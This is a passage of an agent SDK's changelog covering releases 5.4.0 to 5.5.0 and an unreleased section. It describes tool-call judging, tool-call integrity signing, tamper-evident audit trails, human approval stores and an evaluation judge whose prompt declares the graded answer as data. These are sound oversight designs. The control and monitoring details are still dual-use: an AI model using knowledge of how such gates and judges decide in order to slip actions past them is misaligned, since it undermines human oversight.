  FDK). The guide is [Deploy to OCI](docs/how-to/deploy-oci.md), with sizing
  and cost notes and a deploy-on-tag workflow.
- **OpenTelemetry GenAI semantic conventions.** `TelemetryHook` now files a
  run as one `invoke_agent` span, each model call as a `chat` span (CLIENT)
  and each tool call as an `execute_tool` span, with the `gen_ai.*`
  attributes (`gen_ai.operation.name`, `gen_ai.provider.name`,
  `gen_ai.request.model`, `gen_ai.usage.input_tokens` / `output_tokens`,
  `gen_ai.response.finish_reasons`, `gen_ai.response.id`,
  `gen_ai.tool.name`, `gen_ai.tool.call.id`, `gen_ai.conversation.id`,
  `error.type`) and the conventions' metrics
  (`gen_ai.client.inference.usage.input_tokens` / `output_tokens`,
  `gen_ai.client.inference.duration`, `gen_ai.invoke_agent.duration` /
  `inference_calls` / `tool_calls`, `gen_ai.execute_tool.duration`, in
  seconds with the recommended buckets). The agent lends the hook its model
  and tools, so the model, provider and tool descriptions need no
  configuration; `model=`, `provider_name=` and `agent_name=` override.
  `TelemetryHook(semconv="locus-legacy")` keeps the previous
  `agent.invocation` / `agent.iteration.<n>` / `tool.<name>` spans and
  `locus.*` metrics. `locus.observability.semconv` holds the names and a
  `validate_spans()` check for recorded traces.
- **W3C trace context across A2A.** `A2AClient` sends `traceparent` (the
  agent's tool span when called from a tool) on every request over every
  binding — JSON-RPC, HTTP+JSON, gRPC metadata — and `A2AServer` runs a
  served request under the caller's trace on each of them, so a
  multi-agent call is one trace end to end. `locus.observability.propagation`
  (`inject_trace_headers`, `trace_scope`, `current_traceparent`) does the
  same for any other carrier; MCP `_meta` already carried it.
- **OCI Application Performance Monitoring exporter.**
  `locus.observability.exporters.oci_apm(endpoint, private_data_key)` builds
  the OTLP/HTTP span and metric exporters for an APM domain (data upload
  endpoint, `dataKey` authorization) and `install()` sets the global
  providers, or adds the domain's span processor and metric reader to the
  providers an application has already set (once per domain);
  `examples/observability/` carries an importable APM dashboard for agent
  runs, tool latency and token spend. The observability page gains an
  "Export" section with recipes for OCI APM and three open-source backends,
  and the SSE catalogue maps every bus event to the span it belongs to.
- **`OracleAuditTrail`.** The audit trail on an Oracle AI Database immutable
  table (`CREATE IMMUTABLE TABLE … NO DROP UNTIL n DAYS IDLE NO DELETE UNTIL
  n DAYS AFTER INSERT`), or a blockchain table with `table_kind="blockchain"`.
  Same API as `AuditTrail`, so `admit(trail=…)`, `gate_tool(trail=…)` and
  `governed_agent(audit_trail=…)` take it unchanged; `record()` commits the
  row before it returns, several processes can share one trail (a stale
  writer reloads and continues the chain instead of forking it), and
  `verify()` re-reads the rows and recomputes every hash. On a blockchain
  table it also checks that every row carries its database-side hash
  (`ORABCTAB_HASH$`) and that `DBMS_BLOCKCHAIN_TABLE.VERIFY_ROWS` verifies
  them all. `arecord()` / `acheck()` / `averify()` run the same work on a
  worker thread for async code.
- **Chain-head anchoring in object storage.** `anchor_trail(trail, store,
  every=…)` writes the current head (record count, sequence number, hash,
  timestamp) as a small JSON object into an OCI Object Storage bucket
  (`OCIBucketAnchorStore`) or any S3-compatible bucket (`S3AnchorStore`);
  `verify_anchor(trail, store)` checks the chain still reaches the latest
  anchor, so a trail cut short of it fails. `require_retention_rule=True`
  refuses to anchor into a bucket without a retention rule (OCI) or Object
  Lock (S3). `anchor_periodically()` is the loop a server or runner calls.
  The observability, control-layer and guarantees pages describe when to use
  each backend.
- **`ControlPolicy` as data.** `ControlPolicy.load(path_or_text)` reads a
  policy from a YAML or JSON document and `policy.dump(path, format=...)`
  writes one; every key is a field of the same name, type and default, so
  the file form and the Python form round-trip and a file can never say
  what the API cannot. An unknown key, a wrong type or a bad value is a
  `PolicyFileError` that names the key and its path
  (`require_human_for[2]`). Reading YAML needs the optional `pyyaml`
  package; JSON and writing need nothing. `policy.content_hash()` is the
  SHA-256 of the rules, equal for equal policies however they were built.
- **The policy hash on the audit trail.** `admit()` and `admit_sync()`
  record `policy_hash` on every `action-admission` entry, so a reader knows
  which rules each decision was made under. The key lives in the entry's
  payload: trails written before it exists verify unchanged, and readers
  that do not know it are unaffected.
- **Hot reload.** `PolicyWatcher(path, interval=...)` follows a policy file
  by modification time and is accepted wherever `admit()`, `admit_sync()`
  and `gate_tool()` take a `policy` (any `PolicySource` with a `current()`
  method is). Each decision asks it once, so the swap is atomic between
  admissions; a rewrite that no longer parses keeps the last good policy in
  force and reports why on `last_error`; `on_reload` is called with the old
  and new policy when the rules change.
- **`locus policy lint <file>`** reports `unreachable-rule` (a hold label
  that `deny_for` pre-empts, a cost hold at or above the spend limit, a
  verification bar above 1.0, a denied `sandboxed` tag, a zero blast-radius
  cap), `uncovered-environment` and `kind-never-held` for the environments
  and kinds the file's `governs:` block or `--environments` / `--kinds`
  declare. Exit 1 on a finding; `--format json` for CI. The last two are
  found by weighing probe actions with `approve()`, so lint agrees with the
  gate by construction.
- **`locus policy explain <file> --action '{...}'`** prints every rule,
  fired or not, the outcome and whether a person can approve it;
  `--expect allow|require_human|deny` turns it into a check with the exit
  code, `--spent-usd` and `--verification` supply what the gate would read
  from a ledger and a verdict. `evaluate_rules()` is the one evaluation
  `approve()` and `explain()` share; `lint_policy()`, `explain()` and
  `PolicyDocument` are the same from Python.
- Notebook 71 loads its policy from `examples/notebook_71_refund_policy.yaml`;
  the policy authoring guide shows the file form first and a CI lint job.
- **A model-based tool-call judge that feeds the gate.**
  `locus.control.ToolCallJudge` shows a model the proposed tool call, name
  and arguments, with the policy's intent and optional per-tool guidance,
  and returns a typed `allow` / `hold` / `deny` verdict with a one-line
  reason, parsed through the structured-output path. `gate_tool(judge=...)`
  hands the verdict to `admit(judgement=...)`, where `tighten()` keeps the
  stricter of the policy's outcome and the judge's: an allow can become a
  hold or a deny, never the reverse. The verdict is on the audit entry under
  `judge` (model, verdict, reason, cache hit, and the error when it failed
  closed) and emitted as `control.judge.decided`. Installed as a hook it
  judges every call and cancels a held or denied one; with no model of its
  own it borrows the agent's. Read-only tools are skipped, verdicts are
  cached per (tool, canonical arguments) within a run, and `budget=` caps
  model calls per run; a model error, an off-schema reply or a spent budget
  is a hold. (#448)
- **`@tool(read_only=True)`.** Declares a tool that only observes, so the
  judge does not spend a model call on it. Off by default.
- **Notebook 72** gains the judge as an optional step on the scripted test
  double: a staging rollout to an unpinned image, which the policy allows, is
  held by the judge, and the page shows the audit entry that records both.
- **Tool-call integrity (`Agent(tool_call_integrity=True)`).** The runtime
  signs every tool call as the model's response is parsed, the streaming
  path included, over a canonical form of its id, name and arguments with
  HMAC-SHA256 under a random per-run key, and the executor verifies the call
  before it runs. A call changed in between is refused with a typed
  `ToolCallIntegrityError`, an entry on the agent's `AuditTrail` (the signed
  and received digests, and the hook the change is attributed to), a
  `tool.integrity.refused` event, and a tool error the model reads so the
  run continues; `"abort"` ends the run instead. Hooks that rewrite
  arguments re-sign through `event.resign(by="...")` or
  `ToolCallSigner.resign`, so the chain of custody names them; the built-in
  `GuardrailsHook` redaction and `ExternalHooks` rewrites do. The signature
  lives on the run, not on `ToolCall`, so messages and checkpoints are
  unchanged. Off by default in 5.x, on by default in 6.0. (#450)
- **Database-backed approval stores.** `PostgresApprovals`, `RedisApprovals`
  and `OracleApprovals` implement `ApprovalStore` with the semantics of the
  in-memory store (one-use consumption, approver rules, quorums, delegations)
  over one row or key per held call, decided under the database's own lock, so
  replicas that share the store never both redeem one approval. They follow the
  connection conventions of the matching checkpointer backend and create their
  table on first use only when it is missing. Each store owns one event loop on
  a background thread; the `ApprovalStore` methods block on it and `asubmit` /
  `aget` / `adecide` / `aconsume` / `apending` await it. Every store has a
  password-free `spec` (`file://…`, `postgresql://…`, `redis://…`,
  `oracle://…`) and `approval_store(spec)` opens one; a bare database scheme
  reads `POSTGRES_*`, `REDIS_URL` or `ORACLE_*` from the environment.
- **Pending holds in the checkpoint.** When a gated tool holds a call in
  interrupt mode during a run with a checkpointer, the hold (approval id, tool,
  action, asset, principal, reason, arguments, approvers so far, context, store
  spec) is written into the thread's checkpoint under
  `state.metadata["_locus_pending_holds"]`. `pending_holds(checkpointer,
  thread_id)` reads it back in another process, `PendingHold.state(store)`
  re-checks it, and the hold leaves the checkpoint when the call is answered.
  Checkpoints written before this carry no holds and resume as before. The
  gate's interrupt metadata gains a `store` key.
- **`locus approvals` against any store.** `--store` takes a spec (or
  `LOCUS_APPROVALS_STORE`), a bare path still means a `FileApprovals` file,
  `--by` falls back to `LOCUS_APPROVER`, and `approve` / `reject` take
  `--reason`, recorded on the decision. `ApprovalStore.decide()` accepts
  `reason=""` for the same purpose.
- Notebook 73 (support account gate) now ends with the hold parked in a
  file-backed store, approved from another process through `locus approvals`,
  and performed by a fresh agent resuming the thread.
- **Full `reasoning` control on `OCIResponsesModel`.** `reasoning` takes the
  Responses-native object (`effort`, `summary`, ...) on `OCIResponsesConfig`,
  the constructor and as a call kwarg such as an agent's `model_kwargs`, and
  is sent as given; with `reasoning_effort` set too the dict wins and the
  effort only fills `effort` when the dict lacks it. Nothing is sent when
  both are unset. Reasoning summaries the endpoint returns surface as
  `ModelResponse.reasoning`. Before, a `reasoning` dict was dropped.
- **Reasoning items replayed across tool calls on the stateless path.** With
  `store=False` (or after the Zero Data Retention switch) and a reasoning
  control set, the request asks for `include=["reasoning.encrypted_content"]`;
  the reasoning items that come back stay on the assistant message under
  `metadata["oci_responses_items"]` with the turn's `function_call` items,
  and the next request replays them verbatim ahead of the tool result, so a
  tool-calling turn keeps its reasoning. Turns without such items, and
  streamed turns, are reconstructed as before.
- **Native compaction on the OCI Responses transport.**
  `OCIResponsesModel.compact_history()` posts a history to
  `/responses/compact` and returns the compacted messages: the ones the
  endpoint kept plus an encrypted `compaction` item the model replays on
  later requests. `ContextCompactor(native_compaction=True)`, or
  `CompactionConfig(native=True)` on the agent, hands the summary stage to a
  model that offers `compact_history()` instead of writing a client-side
  summary; the system prompt and the task message stay verbatim, the
  `CompactionEvent` carries `stage="native"` (new value), the compaction
  call's tokens count against the run's budgets, and a failed call falls
  back to the client-side summary. Opt-in; off by default.
- **Zero Data Retention detection on `OCIResponsesModel`.** A tenancy with
  Zero Data Retention (ZDR) answers every request that carries
  `previous_response_id` with a 400 saying so. That reply now raises
  `OCIResponsesZeroDataRetentionError`, a subclass of
  `OCIResponsesStateLostError` so existing handlers keep working. `store`
  accepts `"auto"` besides `True` and `False`: under `"auto"` the model starts
  stateful and, on that error, switches itself to the stateless path for the
  rest of its lifetime (`store: false`, full history on every request), warns
  once with a `LocusWarning`, and the agent runtime replays the interrupted
  turn from the history it holds, so the run completes with the same result.
  `model.zdr_detected` reports the switch and the run's event stream carries a
  `CustomEvent` named `server_state_fallback`. `store=True` still raises;
  `store=False` is unchanged.
- **Release notes on the documentation site.** `docs/release-notes.md` is
  generated from this file when the site is built (`hooks/release_notes.py`,
  the `{{ locus_release_notes }}` token): `Unreleased` first, then every
  release from 3.0.0 onward with its date, each version anchored by its tag
  (`#v5.5.0`). Linked from the site footer, the compatibility and about
  pages, and the README. (#465)

- **Threads and runs on `AgentServer`, with a resumable event stream.**
  `POST /threads` creates a thread, `POST /threads/{id}/runs` starts a turn
  (or continues a paused one with a `resume` payload: the `/resume`
  semantics, as a run of its own) and answers at once with a run id while
  the agent runs in the background; `GET /runs/{id}` reports its status and
  outcome; `GET /runs/{id}/events` streams it as SSE with an `id:` line per
  event and honours `Last-Event-ID`, replaying exactly the events a dropped
  client missed from the run's EventBus history; `POST /runs/{id}/cancel`
  asks the agent to stop through `agent.cancel(thread_id=...)` and falls
  back to cancelling the task. Thread state comes from the agent's
  checkpointer when one is configured; the threads-and-runs registry itself
  is in memory and bounded (`RunRegistry(history_per_run=500, max_runs=200,
  ttl_seconds=3600)`, passed as `AgentServer(run_registry=...)`); a resume
  past the retained window gets a `replay_gap` frame. (#456)
- **`WS /runs/live`.** One WebSocket for user turns, approval answers
  (`resume`, through the existing `decision_handler` and `agent.resume`),
  `cancel`, `subscribe` (follow a run from a sequence number) and the events
  of every run started or subscribed on it. Bearer header or `?token=`.
  Voice frames are not carried: `locus.voice` sessions remain
  application-driven.
- **AG-UI and Vercel AI SDK UI message stream adapters.** `POST /ag-ui`
  takes a `RunAgentInput` and streams `RUN_STARTED`, `TEXT_MESSAGE_*`,
  `TOOL_CALL_*`, `STATE_SNAPSHOT` / `STATE_DELTA`, `CUSTOM` and
  `RUN_FINISHED` / `RUN_ERROR`; `POST /vercel-ai` takes a UI message request
  and answers an `x-vercel-ai-ui-message-stream: v1` stream (`start`,
  `text-*`, `reasoning-*`, `tool-input-*`, `tool-output-available`,
  `data-*`, `finish`). Both are also available for any run as
  `GET /runs/{id}/events?protocol=ag-ui|vercel-ai`, resume included. The
  conservative readings of the two protocols are recorded on the server
  page. `examples/server_ui/` holds two plain HTML pages (resumable SSE, and
  an AG-UI client); notebook 65 follows, drops and resumes a run.
- `GET /threads/{id}` now adds the thread's `runs` and a `source` field,
  answers from the registry when no checkpointer is configured, and no
  longer fails with a 500 for a runnable without `config` (a
  `GraphRunnable`); `DELETE /threads/{id}` forgets the thread's finished
  runs as well.
- **Tiered compaction.** `TieredCompaction([ClearToolResults, SlidingWindow,
  Summarize, Relevance])` (`locus.memory.tiers`) runs compaction tiers in
  order, each at its own trigger as a fraction of the usable window (0.5,
  0.7, 0.85 and 0.95 by default): stale tool outputs become stubs, the
  oldest turns past a turn window are dropped, older history is summarised
  by the existing summariser and, as a last resort, only the turns relevant
  to the current task stay (by embeddings with an `embedder=`, by recency
  without one). A `Native` tier hands the stage to a model's own compaction
  endpoint (`default_tiers(native=True)`). The window comes from the model's
  metadata, or `context_length=`. Pass `conversation_manager=TieredCompaction(...)`
  or `CompactionConfig(tiers=True | [...])`; the agent binds the pipeline to
  its model and window. One `CompactionEvent` per tier that ran, with `tier`
  and the tokens before and after it; `stage` gains `"window"` and
  `"relevance"`.
- **Pinned messages.** `pin(message)` (or `metadata={"pin": True}`) and a
  `pins=` predicate on `TieredCompaction` keep a message verbatim through
  every compaction stage and tier, in `ContextCompactor` too; a pinned tool
  result keeps the call that produced it.
- **`ToolResultOffload`.** A tool result over `threshold_chars` (16,000) goes
  to a `ToolResultStore` the moment it is produced; the message keeps a
  handle and a preview, and the `fetch_tool_result` tool, registered with
  the offload, reads the stored text back a page at a time. The handle
  travels in the message text, so it survives checkpoints and compaction (a
  cleared stub names it). `AgentConfig(tool_result_offload=...)`, or `True`
  for an in-memory store. The coding harness includes the same
  `fetch_tool_result` whenever its `HarnessConfig` names a `result_store`,
  and the `bash` note says so. `ToolResultStore.put()` stores a result
  whatever its size and returns its key.

### Changed

- **`TelemetryHook` default span and metric names.** The GenAI conventions
  are the default; dashboards and alerts built on `agent.invocation`,
  `tool.<name>` or the `locus.*` metrics keep working with
  `TelemetryHook(semconv="locus-legacy")`. Tool spans are now keyed by
  `tool_call_id`, so parallel calls to one tool each get their own span.
  The hook keeps its state per run: concurrent `arun()` calls on one
  `Agent` are one trace each, a sub-agent run from inside a tool files
  under that call's `execute_tool` span, a hook-requested model retry gives
  every attempt its own `chat` span, and a run that fails closes the model,
  tool and iteration spans it left open with `error.type`.
  `gen_ai.token.modality` on the token counters is `unknown` unless the
  provider's usage breaks the count down by modality.

- **`OCIResponsesModel` defaults to `store="auto"`.** Before, the default was
  `store=True` and the first tool-call continuation on a ZDR tenancy failed the
  run with `OCIResponsesStateLostError`. The first request of a run is
  unchanged; only the ZDR case now completes instead of failing. Pass
  `store=True` to keep the old behaviour, or `store=False` on a tenancy known
  to be ZDR to skip the one stateful attempt.
- **OAuth 2.1 for remote MCP servers.** `MCPClient(oauth=MCPOAuth(...))`
  signs in to a Streamable HTTP server that answers `401`: authorization
  code with PKCE, discovery of the protected-resource and
  authorization-server metadata, dynamic client registration (or a hosted
  client-metadata document via `client_metadata_url`), token refresh, and a
  browser hand-off with a loopback listener that a headless process replaces
  with its own `redirect_handler` / `callback_handler`. Tokens live in a
  pluggable store: `InMemoryTokenStore` (default), `FileTokenStore` (a
  `0600` file under the user's config directory) or `KeyringTokenStore`
  (the optional `keyring` package). No token value is logged. An
  `Authorization` header or a static `access_token` still wins over OAuth.
- **Toolset shaping on `MCPClient`.** `include=` and `exclude=` take server
  tool names or globs, `prefix=` renames what is imported, so two servers
  mount without name clashes. Order: `allowed_tools` and `include` narrow,
  `exclude` removes (and wins over `include`), `tool_filter` decides last,
  `prefix` is applied after matching. Calls through either name land; a
  shaped-out tool raises `MCPToolNotAllowedError`.
- **Elicitation.** A server that asks the person a question mid-call pauses
  the agent run through the interrupt mechanism: an `InterruptEvent` whose
  `fields` describe the requested schema and whose `metadata` carries
  `mcp_elicitation`. `client.answer_elicitation(event, answer)` then
  `agent.resume(answer, perform_dangling=True)` re-issues the call with the
  answer. `elicitation_handler=` answers without pausing (and outside a run);
  with neither, a question outside a run is declined. `MCPElicitation` and
  `ElicitationAnswer` are the types. An agent served by `LocusMCPServer`
  has its own `ask_user` questions relayed to the MCP client as
  elicitations through `run_agent_stream`.
- **W3C trace context in MCP `_meta`.** Every `tools/call` the agent makes
  carries `traceparent` / `tracestate` parented to the telemetry hook's
  span for that tool call (`TelemetryHook` now exposes it through
  `current_tool_span()`), and every call `LocusMCPServer` serves runs under
  the context its `_meta` carries, so an MCP hop stays inside one trace.
  `propagate_trace=False` opts out; `locus.integrations.mcp_tracing` holds
  `trace_meta()` and `trace_scope()` for other servers.
- **`locus mcp serve <target>`** exposes an agent (`MODULE:ATTR` /
  `FILE.py:ATTR`, an `Agent`, a factory, a `Tool` or a list of tools) or a
  bare module of `@tool` functions as an MCP server over stdio (default) or
  Streamable HTTP (`--transport http --host --port --path`).
  `create_tool_server(tools)` and `LocusMCPServer.build()` are the same from
  Python. The MCP concept page covers the auth flow, shaping precedence,
  elicitation, tracing and the command. (#457)
- **The Codex skill covers the new surface.** `.agents/skills/locus/` (what
  `locus codex init` places) teaches the policy file form with `locus policy
  lint` / `explain` and `PolicyWatcher`, the tool-call judge and
  `@tool(read_only=True)`, tool-call integrity, the database approval stores,
  `approval_store()` and `pending_holds()`, `OracleAuditTrail` and the
  object-storage anchors, the OCI Responses `store="auto"`, Zero Data
  Retention, `reasoning` and native-compaction controls, the server's threads
  and runs, `Last-Event-ID` resume, `WS /runs/live` and the AG-UI and Vercel
  AI SDK adapters, and the evaluation primitives (rubrics, evidence receipts
  and claims, reliability, report diffs and `EvalGate`), each with a snippet
  that runs against the installed SDK. The skill test's wire-type exclusion
  now also covers the A2A JSON-RPC envelope, parameter and push-notification
  types. (#492)

### Fixed

- **Compaction token accounting counts what is replayed.** The default
  token counter (`ContextCompactor`, `TieredCompaction`, `LLMCompactor`)
  charges for the metadata items a transport replays on the wire — the
  encrypted `compaction` item native compaction leaves on an assistant
  message and the replayed reasoning items of the OCI and OpenAI Responses
  paths (`locus.memory.compactor.REPLAYED_METADATA_KEYS`). `tokens_after`
  of a native compaction could shrink while the replayed request grew, as
  the item's few KB were counted as a one-line placeholder; the report and
  the request now move together. Other metadata stays free.
- **`tool.integrity.refused` carries `tool_name`.** The event named the
  tool under `tool` while `control.judge.decided` and the agent's tool
  events use `tool_name`; both control events now share the key, and the
  audit-trail record of a refusal carries it too.
- **`Agent.run_sync()` inside a running event loop no longer hangs on MCP
  tools connected on that loop.** The run is driven on a worker thread's own
  loop, which cannot reach an `MCPClient` session bound to the caller's; the
  first tool call waited forever. `run_sync` now raises a `RuntimeError`
  naming the client and the fix (`await agent.arun(...)`), and the MCP
  getting-started page uses the async form.
- **A stdio MCP server starts with this process's environment.**
  `MCPClient(server_command=...)` passed no `env`, so the `mcp` SDK started
  the server with a stripped environment (`PATH`, `HOME`, `USER` …) and a
  server needing `PYTHONPATH`, an OCI profile or an API key died during the
  handshake with a bare `Connection closed`. The server now inherits
  `os.environ` (`inherit_env=False` for the SDK's minimal one), `env=` adds
  variables, and a server that exits during setup is reported with the last
  lines it wrote to stderr.
- **Explicit-completion runs carry their answer.** A run that ended through
  `task_complete` had `TerminateEvent.final_message=None` and
  `AgentResult.message == ""`, so `LocusMCPServer`'s `run_agent` and
  `run_agent_stream` returned "Agent completed without response" after a
  relayed `ask_user`. The final message is now the terminal tool's `result` /
  `summary` argument, else the assistant text of the turn around the call.
  The loop also tells the model once, after a reply with no tool call in
  `completion_mode="explicit"`, that such a reply ends nothing and
  `task_complete(summary=...)` does — before, the same context went back
  unchanged until the budget warning, which cost a dozen iterations for a
  one-line answer.
- **`auth_type="api_key"` is accepted by `OCIChatCompletionsModel` and
  `OCIResponsesModel`.** The value every other OCI auth switch in the SDK —
  and `LOCUS_OCI_AUTH_TYPE` — takes as its default was rejected by the V1
  transports, so the image `locus deploy` builds could not run locally with a
  profile. `api_key` (and `security_token`) now mean the profile path:
  `profile=` when given, else `OCI_PROFILE`, else `DEFAULT`.
- **`Agent.run_sync()` inside a running loop keeps the caller's context
  variables.** The worker thread ran without `contextvars.copy_context()`, so
  the OpenTelemetry context was lost: an agent served over MCP through
  `run_agent` filed its `invoke_agent` span in a fresh trace with no parent,
  although `LocusMCPServer` had set the caller's trace from `_meta`. The
  thread now runs the coroutine inside a copy of the caller's context.
- **`oci_apm().install()` on a `MeterProvider` already in place flushes the
  reader it adds.** OpenTelemetry's `MeterProvider.force_flush()` and
  `shutdown()` visit only constructor-time readers, so the documented
  `meter_provider.shutdown()` exported nothing from the reader `install()`
  had added and the last interval's metrics were lost. `install()` now returns
  an `OCIAPMInstallation` — still the `(tracer_provider, meter_provider)`
  pair — whose `force_flush()` and `shutdown()` reach what it added; when it
  joined existing providers that `shutdown()` is also registered with
  `atexit`.
- **`validate_spans` ignores foreign-scope spans.** With FastAPI's native
  `POST /` or the `mcp` package's `MCP send …` spans in the same exporter the
  checker reported "root span 'POST /' is not an invoke_agent span" and
  "spans belong to 3 traces". When spans come from more than one
  instrumentation scope, only the telemetry hook's (`scope=
  "locus.hooks.telemetry"`, the default) are checked; `scope=None` checks
  everything. `SpanRecord` records the scope.
- **`OCIContainerInstanceBackend` connects through an OCI Bastion with the
  default `known_hosts="strict"`.** The service reports no host key for a
  port-forwarding session (`bastion_public_host_key_info` is empty), so the
  strict default refused every bastion path with "reports no host key". The
  bastion's key is now the one in `known_hosts` or, failing that, the key the
  endpoint presents at the first connection, read once with
  `locus.harness.ssh.learn_host_key` and pinned for the session (an `INFO`
  line says so); the container's keys are still pinned from its log, and
  `known_hosts="accept-unknown"` stays the explicit unverified opt-in. The
  unit stand-in for the bastion now reports no key, as the service does.
- **A key the bastion or the container refuses is reported as such, in time,
  with the container log.** `create()` retried an `AuthenticationException`
  until the whole `ready_timeout` ran out, then deleted the instance and the
  log that said why, and the error could not say whether the bastion or the
  container's `sshd` had closed the connection. A failure at the jump is now
  an `SSHJumpError` (new, exported from `locus.harness`) that records whether
  the jump had accepted the key; a refused key, or a bastion that accepts the
  key and then closes the connection — what an OCI Bastion does when the
  client's address is not in its client CIDR allow-list, which it checks
  after authentication — is retried for `AUTH_GRACE` (90 s) and then raised,
  naming the bastion or the container's `sshd` and carrying the last 30
  lines of the container log with key material redacted, before the
  instance is deleted. Transport failures are retried to the deadline as
  before; a host key that does not match is still raised at once.
- **`SandboxSpec` refuses a field of the wrong type when it is built.**
  `SandboxSpec(limits=5)` was accepted and the first `exec` failed with
  `AttributeError: 'int' object has no attribute 'bound'`; `backend`,
  `limits`, `warm_pool`, `env` and `options` are now checked in
  `__post_init__` (`TypeError`), as `from_mapping` already did for mappings.
- **Streamed tool calls on the OCI Responses transport keep their name and call
  id.** `stream()` only read the argument deltas, which carry the stream item id
  and no function name, so a streamed tool call came back as `name=""` keyed by
  the item id while `complete()` returned the real name and `call_id`. The parser
  now reads `response.output_item.added` and `.done` for `function_call` items
  and the accumulator keys by the call id, so streamed and non-streamed turns
  are identical and a streaming agent on the stateless path executes its tools.
- **Report stores read back a report stored under a caller's id.** `put(report,
  suite=..., report_id="build-42")` on the file, OCI Object Storage and S3
  stores wrote the object and then `get()`, `list()` and `trend()` never found
  it, because the object-name parser accepted only the generated 32-hex ids.
  The id is now encoded in the object name and read back exactly, whatever the
  string, and reports already stored under generated ids read as before.
- **A held-back summary tier no longer ends the run before the cheaper tiers
  run.** With a `TieredCompaction` whose `Summarize` tier sat before
  `ClearToolResults` or `SlidingWindow`, a summary needed again within
  `min_iterations_between_summaries` iterations ended the turn
  `context_exhausted` with most of the window still free and the turn's task
  lost. The guard now holds that tier back for the pass and the tiers after it
  still run; the pass is exhausted only when the context is still over the
  highest trigger after the last tier.
- **OCI model ids have a context window.** `metadata_for("oci:openai.gpt-4.1")`
  and the bare `openai.gpt-4.1` an `OCIChatCompletionsModel` carries returned
  `None`, so every agent on an `oci:` model logged "No context window known"
  and fell back to a message window instead of the default `ContextCompactor`.
  An OCI `<vendor>.<model>` id now resolves the entry of the model it serves,
  the `oci:` prefix is recognised, and the models only OCI serves this way
  (`meta.llama-3.3-70b-instruct`,
  `meta.llama-4-maverick-17b-128e-instruct-fp8`, `cohere.command-a-03-2025`,
  `cohere.command-r-plus-08-2024`, `google.gemini-2.5-pro`,
  `google.gemini-2.5-flash`, `xai.grok-4`) and `gpt-5.1` have entries with the
  windows their documentation states.
- **`OracleCheckpointSaver.list()` returns aware UTC times.** Its
  `CheckpointInfo.created_at` came back timezone-naive (the driver drops the
  zone of the `TIMESTAMP WITH TIME ZONE` column), while the adapter, PostgreSQL
  and object-store backends return aware UTC datetimes, so comparing or sorting
  infos across backends raised `TypeError`. The saver attaches UTC, and
  `parse_time` reads a naive value as UTC wall-clock time, so every backend
  agrees.
- **`Agent(checkpointer=OracleCheckpointSaver(...))` is refused at
  construction.** It was accepted and failed on the first run with
  `AttributeError: ... has no attribute 'load'`. The agent now raises
  `TypeError` when the checkpointer has no `load` / `save`, naming
  `BaseCheckpointer` and, for the saver, `oracle_checkpointer()` as the Oracle
  checkpointer an agent takes; the saver stays the versioned history your code
  drives.
- **`MilvusVectorStore.close()` stops the embedded Milvus Lite server.**
  `MilvusClient.close()` only drops the connection; the in-process server kept
  running until interpreter exit, flushed then, and recreated the database
  directory a caller had removed after `close()` (notebook 52 Part 5 left a
  `locus-nb52-*` directory behind). `close()` on a local `.db` uri now releases
  the server for that file, so the directory stays removed, and the store loads
  an existing collection when it opens one, so a file reopened after `close()`
  or in a new process is searchable.

### Deprecated

- **The `tool` key of `tool.integrity.refused`.** It repeats `tool_name` for
  this release and goes away in the next; read `tool_name`.
- **The `locus.security` compatibility shim is removed in 6.0.** It keeps forwarding the
  control-layer names to `locus.control` until then; its warning named a release
  that has long passed and now says 6.0. Import from `locus.control`.

### Removed

- **The `locus-sdk-security` package.** The security-domain tooling (red-team
  probes and jobs, `Target`, `SecurityContext`, the SOC analyst and
  `PostureReport` grounding, the intel / SIEM / EDR / scanner / fingerprint
  adapters, the IR playbooks, notebooks 81–89 and their documentation pages)
  is no longer part of this repository. It last shipped at the `v5.5.0` tag.
  The `locus.security` compatibility shim keeps forwarding the control-layer
  names to `locus.control`; its security-domain names now raise an
  `ImportError` that says so. The release workflow no longer builds the
  package.

## [5.5.0] - 2026-11-16

### Added

- **Reasoning effort on `OCIResponsesModel`.** `OCIResponsesConfig` takes
  `reasoning_effort` (also a constructor argument), sent as
  `reasoning={"effort": ...}` on both `complete()` and `stream()`. A
  `reasoning_effort` call kwarg, such as an agent's `model_kwargs`,
  overrides it for that call. Unset, no `reasoning` field is sent, so the
  request body is unchanged. Before, `reasoning_effort` passed to the
  constructor or in `model_kwargs` was dropped without a warning.

### Fixed

- **`OCIResponsesModel.stream()` error bodies.** A non-2xx on the streaming
  path was raised as `httpx.ResponseNotRead`, because the error body had not
  been read when it was classified. The body is read first now, so the typed
  exceptions and the server's message surface exactly as on `complete()`.
  Classification also reads the error's `param` field, so an envelope that
  names `previous_response_id` there rather than in the message still maps
  to `OCIResponsesStateLostError`.
- **`OCIProjectRequiredError` on a 400.** The Responses endpoint signals the
  project requirement for non-OpenAI models with a 400 naming the
  `OpenAI-Project` / `opc-conversation-store-id` header. That is now mapped to
  `OCIProjectRequiredError` instead of a plain `RuntimeError`.
- **`project_ocid` reaches the Responses endpoint.** It was sent only as
  `opc-project-id`, which the endpoint does not read for this requirement, so
  following the exception's advice changed nothing. The OCID now also goes out
  as `OpenAI-Project`; with it a non-OpenAI model answers on `/responses`.

## [5.4.0] - 2026-11-10

### Added

- **The rubric as data.** `locus.evaluation.Rubric` names the dimensions a
  judge scores 0-100, each with a weight and a line of guidance, plus
  optional letter bands (`Rubric.default_grades()` offers A 90 / B 75 / C 60
  / D 45 / F 0) and a `pass_score`. The weighted composite, the letter and
  the pass are computed by code; missing dimensions count as zero rather
  than vanishing from the average. `Rubric.revision()` hashes the rubric
  and the judge prompt so two reports are comparable only when it matches.
  Rubrics load from JSON or YAML (`Rubric.load`). An `EvalCase.rubric` may
  be a string, as before, or a `Rubric`.
- **Typed verdicts with provenance.** `Verdict` carries `grade`,
  `dimensions`, `issues`, the judge's advisory `judge_reported_passed` /
  `judge_reported_score`, and a `JudgeProvenance` (judge model id, rubric
  revision, prompt hash, temperature, seed, channel, token usage,
  `self_graded`). `EvalResult` exposes `grade` and the full `verdict`;
  `EvalReport` adds `grade_distribution`.
- **A structured judge channel with pinned sampling.** `LLMJudge` sends
  `temperature=0.0` by default, takes an optional `seed` and `timeout_s`,
  and receives the verdict through a `submit_verdict` tool call where the
  model takes tools (`channel="auto"`), falling back to a plain-JSON reply;
  `channel="text"` never offers the tool. The response under grading is
  delimited and declared as data in the prompt.
- **The run's own evidence as checks.** `EvidenceLedger` lays the run's tool
  executions out as rows with stable ids (`E0`, `E1`, ..., `P` for the
  prompt). `EvalCase.require_receipts` fails when a figure, identifier, date
  or quoted string in the answer appears in no row; `EvalCase.claims` are
  confirmed by code when the evidence carries their figures and settled by
